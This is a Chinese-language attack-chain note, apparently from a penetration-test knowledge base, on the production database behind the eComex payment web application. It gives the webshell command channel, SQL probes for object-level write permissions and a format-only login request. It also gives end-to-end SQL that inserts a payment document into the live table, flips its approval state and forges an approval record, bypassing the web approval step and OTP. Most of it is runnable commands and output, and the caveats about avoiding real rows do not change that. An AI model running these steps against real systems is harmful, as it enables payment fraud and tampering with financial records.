# eComex 生产库数据源账号的过度授权：对 dbo.cemaesol 持有 UPDATE+INSERT

> 定位：本条是 kb id=1089（"数据源口令还原 → 只读登录 → 业务库枚举"）的**下一步**。
> 1089 的结论是「非 sysadmin、数据面只读」；本条证明这个定性不完整 ——
> 账号虽然没有 db_datawriter，却在**对象级**被授予了写权限，足以绕过整个 Web 审批流程。

## 0. 攻击链位置

```
公网 /eComexWEB/login.action
  └─ Struts2 S2-016 → JSP WebShell on <APP_HOST>                  [kb 1084]
       ├─ 读 WebSphere profile resources.xml → JDBC 坐标 + {xor} 口令 [kb 1087]
       ├─ 还原口令 → 登录 <DB_HOST>:1433/<DB> → 只读枚举            [kb 1089]
       └─ 【本条】零行探针判对象级写权限 → 证"只读账号"可改审批态
            └─ 【§8 增量】合成单据端到端：页面侧真的从"待审"翻成"已批"
```

## 1. 前置条件

1. 已在部署 eComexWEB 的 Windows/WebSphere 主机上有命令执行（低权域服务账号即可）。
2. 已取到 eComexTRN 数据源账号口令（resources.xml 的 `{xor}` 可逆混淆，见 kb 1087/1089）。
3. 有一个「给输入文件 + 执行 + 读回显」的查询通道。本例：
   - `POST /eComexWEB/m.jsp`，body `n=<cmd 片段>`，把 SQL 写进
     `C:\ProgramData\<DIR>\artx_sql3.txt`；
   - `cd /d C:\ProgramData\<DIR> & cscript //nologo q3.vbs` 执行取数器
     （VBScript：`ADODB.Connection` → `SQLOLEDB` → `Data Source=<DB_HOST>,1433;Initial Catalog=<DB>;User ID=<DB_USER>;Password=<REDACTED>`），
     结果回写到回显文件。
   - 通道只吃单行 cmd，SQL 一律写成一行、**不要用双引号**（会被 cmd 吃掉）。

## 2. 关键认知：别用账号名/角色名代替判权

该账号自述与应用配置都指向「只读取数」：

```
USER_NAME() = <DB_USER>
IS_MEMBER('db_owner')      = 0
IS_MEMBER('db_datawriter') = 0
IS_MEMBER('db_datareader') = 1
IS_SRVROLEMEMBER('sysadmin') = 0
```

**上面每一条都成立，但这并不意味着没有写权限** —— 写权限是以对象级 GRANT 直接授到表上的。
决定性的判据只有 `HAS_PERMS_BY_NAME` 或一次真实（零行）UPDATE。

## 3. 零行探针（不触碰任何真实行）

原理：`UPDATE ... SET col=col WHERE <恒假条件>` 不产生任何行变更，但**需要通过权限检查与语句编译**。
成功返回 `@@ROWCOUNT = 0`；无权限则在执行阶段报 229。

```sql
-- 写进取数器输入文件（一行，注意 SET NOCOUNT ON）
SET NOCOUNT ON; UPDATE dbo.cemaesol SET estado=estado WHERE idsol=-1;
SELECT 'PROBE' AS tag, @@ROWCOUNT AS rc, SUSER_SNAME() AS who;
```

实测回显：

```
PROBE	0	<DB_USER>
```

判读：**没有 229、`rc=0` = UPDATE 权限真实存在**。
注意 `rc=0` 不能读成"没改成功所以没权限"——恒假条件本来就命中 0 行。

## 4. 阴性对照（必做，否则可能把"静默失败"当成功）

同一探针打到一张确认无 UPDATE 权限的表：

```sql
SET NOCOUNT ON; UPDATE dbo.cemaesolaprob SET nombre=nombre WHERE idaprob=-1;
SELECT 'PROBE2' AS tag, @@ROWCOUNT AS rc;
```

实测回显：

```
EXEC_ERR: -2147217911 The UPDATE permission was denied on the object
'cemaesolaprob', database 'comex', schema 'dbo'.
```

说明两点：① 无权限时错误会原样回显，不会静默；② 该目标上确实存在"写权限逐表不同"的授权形态，
探针具备区分能力（正控 + 负控都拿到才下结论）。

## 5. 完整权限矩阵与影响面（一次查完）

```sql
SELECT USER_NAME() AS u,
       IS_MEMBER('db_owner')      AS db_owner,
       IS_MEMBER('db_datawriter') AS dw,
       IS_MEMBER('db_datareader') AS dr,
       HAS_PERMS_BY_NAME('dbo.cemaesol',      'OBJECT','UPDATE') AS cem_upd,
       HAS_PERMS_BY_NAME('dbo.cemaesol',      'OBJECT','INSERT') AS cem_ins,
       HAS_PERMS_BY_NAME('dbo.cemaesol',      'OBJECT','DELETE') AS cem_del,
       HAS_PERMS_BY_NAME('dbo.cemaesolaprob', 'OBJECT','INSERT') AS aprob_ins,
       HAS_PERMS_BY_NAME('dbo.cemaesolaprob', 'OBJECT','UPDATE') AS aprob_upd,
       HAS_PERMS_BY_NAME('dbo.cemaesolaprob', 'OBJECT','DELETE') AS aprob_del;
```

实测结果：

```
<DB_USER> | db_owner=0 db_datawriter=0 db_datareader=1
          | cemaesol{UPD=1, INS=1, DEL=0}  cemaesolaprob{INS=1, UPD=0, DEL=1}
```

影响面（只读 COUNT）：

| 表 | 行数 | 语义 | 账号权限 |
|---|---|---|---|
| dbo.cemaesol | 610,438 | 付款/贸易单据，`estado` 即审批状态 | UPDATE, INSERT（**无 DELETE**） |
| dbo.cemaesolaprob | 612,109 | 审批记录（谁在何时批了什么） | INSERT, DELETE（无 UPDATE） |

组合起来的实际能力：

- 直接 `UPDATE dbo.cemaesol SET estado=... WHERE idsol=...` → **单据状态被翻转**（待审→已批 / 已批→驳回）；
- `INSERT dbo.cemaesol` → 可凭空造一张"合规格"的单据（含金额、受益人、业务类型）；
- `INSERT dbo.cemaesolaprob` → **凭空补一条审批记录行**，让状态变更看起来"有人批过"；
- `DELETE dbo.cemaesolaprob` → 抹掉不利的审批痕迹（不可 UPDATE 反而说明这张表是 append/delete 型日志）。

由此可完全绕过：Web 侧 operator 权限校验、`aprobar` 动作的业务闸门、以及 claveUnica/OTP 双因子。
即"零 Web 凭据、零 OTP"即可制造一张通过审批的付款单据。

## 6. 定性边界与合规

- **默认只做零行探针 + 权限矩阵 + COUNT**，业务数据零改写；报告中必须写明这一点。
- 不要为了"证明写成功"去 UPDATE/INSERT **真实**单据行 —— 改 `estado` 等于改银行单据，属于业务数据篡改。
- 若必须证明「页面侧审批流程真的被绕过」，只能按 §8 用**自建合成单据**，且事前确认账号对 `cemaesol` 有无 DELETE
  （本例无 DELETE → 合成行不可回滚，会残留，需 DBA 清理）。
- 给结论时的措辞：持该数据源口令者**具备**在 DB 层改写审批态与伪造审批记录的能力（已由 229 正负控 + §8 端到端证明），
  而非"已经篡改了真实单据"。
- 口令/连接串一律 `<REDACTED>` 落库；COUNT 可以写，明细不要整表导出。

## 7. 失败排查速查

| 现象 | 常见原因 | 处理 |
|---|---|---|
| `EXEC_ERR: -2147217911 ... permission was denied` | 该对象确实无此权限（可能正是阴性对照） | 换 `HAS_PERMS_BY_NAME` 逐权限位取矩阵，别只用 UPDATE 一个动作下结论 |
| `Ad hoc updates to system catalogs are not allowed` | 目标是系统表 | 说明错误会原样回显；换业务表重测 |
| 无回显 / 回显为空 | 取数器输入文件路径错、cmd 把引号/反斜杠吃掉 | SQL 写成一行、不用双引号；确认 `artx_sql3.txt` 与 `q3.vbs` 同目录 |
| `Cannot open database "<DB>"` | 账号默认库不是目标库 | 显式 `<DB>.dbo.<table>` 或在连接串加 `Initial Catalog` |
| 探针 rc=0 但 `HAS_PERMS_BY_NAME`=0 | 通过角色/组间接授予，或 DENY 叠加 | 查 `sys.database_permissions` 与角色成员；以真实语句结果为准 |
| 想直接验证"能改" | 会污染生产业务数据 | 默认不要做；必须做就走 §8 合成单据 + 先确认 DELETE 权限 |
| 页面判据对不上（应显示 Ingresada 却是拦截页） | F5 ASM 拦页 / 未带会话 cookie / 代理页造成的假 200 | `curl -sk --noproxy '*'`；先拿格式登录会话再 `cargaFormulario.action` |

## 8. 端到端验证：用「合成单据」证明页面侧审批态真的被翻转

> 适用：零行探针已过（§3），但需要一条**可对外展示、页面可观测**的证据链。
> 铁律：只碰自己 INSERT 出来的 `idsol`，绝不动任何真实单据。
> 先查权限：`HAS_PERMS_BY_NAME('dbo.cemaesol','OBJECT','DELETE')`。本例 = 0（ALTER=0），第二个数据源账号也为 0
> → **合成行删不掉**，会永久残留在生产表，必须提前向 DBA 报备/记录 idsol 待清理。无 DELETE 授权时建议止步于 §3。

### 8.1 造一张合成单据（最小字段集，一行 INSERT）

```sql
INSERT INTO dbo.cemaesol
(refsol,cliente,siglaop,beneficiario,impop,divisa,mercado,estado,indbaja,codtipsol,usract,canal,canalnombre,
 indctrlop,indctrldoc,indvalaut,indliq,modulo,tipoopopsol,pasoopopsol,vertipsol,descripcion,
 fecsol,fechorasol,fecing,fechoraing,corrx)
VALUES('999999901',1009,'TTE',0,1234.56,2,NULL,1,0,20202,'SYNTH01',1,'WEB',1,0,0,1,2,57,1,3,
       'PAGO DE SERVICIOS',GETDATE(),GETDATE(),GETDATE(),GETDATE(),NULL);
SELECT SCOPE_IDENTITY();
```

实测回显（tag / 新 idsol / rc）：`INS37491 624422 1`。
要点：`refsol` 用明显不可能与真实业务相同的值；`estado=1` 即"刚录入"；`cliente/codtipsol` 要满足外键与业务校验
（本例 cliente=1009、codtipsol=20202 可通过，说明这些字段未做归属校验）。

### 8.2 页面侧基线（需要一个格式登录伪会话）

```
POST /eComexWEB/login.action
Content-Type: application/x-www-form-urlencoded

usuario=<纯数字>&cuit=<11位>&cuil=<11位>&action:validarAcceso=Generar+Sesion
```

→ 200，拿到 JSESSIONID（该登录只校验字段格式，见 kb 1076）。

```
POST /eComexWEB/cargaFormulario.action
Content-Type: application/x-www-form-urlencoded

numeroSolicitud=<idsol>
```

→ 200，约 1.35 MB。**待审单据的三件套判据（必须同时出现）**：

- 页面文本出现 `Estado` 为 `Ingresada`；
- `<input name="estado" type="hidden" value="EC">`；
- `action:anular` 出现 1 次（可撤销按钮存在）。

### 8.3 翻转审批态（只针对合成 idsol）

```sql
UPDATE dbo.cemaesol SET estado=120, fechoraaprob=GETDATE() WHERE idsol=624422;
SELECT @@ROWCOUNT;
```

实测回显 `UPD37491 1 120`。
**连带影响自检**：翻转前后各查一次全表状态分布

```sql
SELECT estado, COUNT(*) FROM dbo.cemaesol GROUP BY estado;
```

本例只有 `120` 这一档 +1（192230→192231），其余档位不变 → 证明是单行改动、没有批量误伤。

### 8.4 页面侧判据（与真实已批单对齐）

再次 POST `cargaFormulario.action`（同 idsol）：

- Estado 区域为空；
- `<input name="estado" type="hidden" value="">`（值空）；
- `action:anular` 出现 **0** 次。

这与一张真实已批单（同库随机选取的已批 `idsol`）的页面签名一致 → 判定单据已离开"待审"、进入"已批"态，
即 **Web 审批流程被从 DB 层绕过**（无需 operator 角色、无需 aprobar、无需 claveUnica/OTP）。

### 8.5 第二判据：伪造审批记录行

```sql
INSERT INTO dbo.cemaesolaprob
(idsol,refsol,cliente,nombre,cuil,cuit,fechoraaprob,tdoc,nrodoc)
VALUES(624422,'999999901',1009,'SYNTH APPROVER <TAG>',NULL,NULL,GETDATE(),'DNI',1608972);
SELECT SCOPE_IDENTITY();
```

实测回显 `INSAPR37491 805711 1`（`FK_cemaesolaprob_cemaesol` 校验通过，说明与合成单据行成功关联）。
该行可回滚（本表有 DELETE）：

```sql
DELETE FROM dbo.cemaesolaprob WHERE idaprob=805711 AND idsol=624422;
```

→ rc=1。

### 8.6 清理与残留

- `cemaesolaprob` 的合成审批行可删干净；
- `cemaesol` 的合成单据行**删不掉**（无 DELETE 授权，`HAS_PERMS_BY_NAME DELETE=0`），
  会留在生产表里直到 DBA 清理。操作前记录 idsol/refsol/tag，结束后书面移交清理清单。
- 若目标上有触发器/审计表，INSERT 与 UPDATE 都会留痕；这点也要在报告里说明。

### 8.7 判据总结与证伪条件

成立：`INSERT → 页面 Ingresada/EC/anular×1 → UPDATE estado=120 (rc=1，全表分布仅该档+1) → 页面 Estado 空/anular×0（与真实已批单同签名） → cemaesolaprob INSERT 成功`。

不成立（任一即证伪）：
- INSERT 或 UPDATE 返回权限错误（229）或被触发器回滚；
- `estado=120` 后页面仍显示非空 Estado 或仍保留 `action:anular`；
- `cemaesolaprob` INSERT 因 FK 失败。

## 9. 关联条目

- kb 1087：eComexTRN 部署配置暴露 JDBC 坐标与 `{xor}` 口令（凭据来源）。
- kb 1089：口令还原 → 只读登录 → 业务库枚举（本条前置；其"数据面只读"定性由本条修正）。
- kb 1084：Struts2 S2-016 进入落地主机。
- kb 1080：任意 Nro Cliente 取数面（Web 侧对照面）。
- kb 1076：login.action 仅校验格式即可签发已认证会话（§8.2 的会话来源）。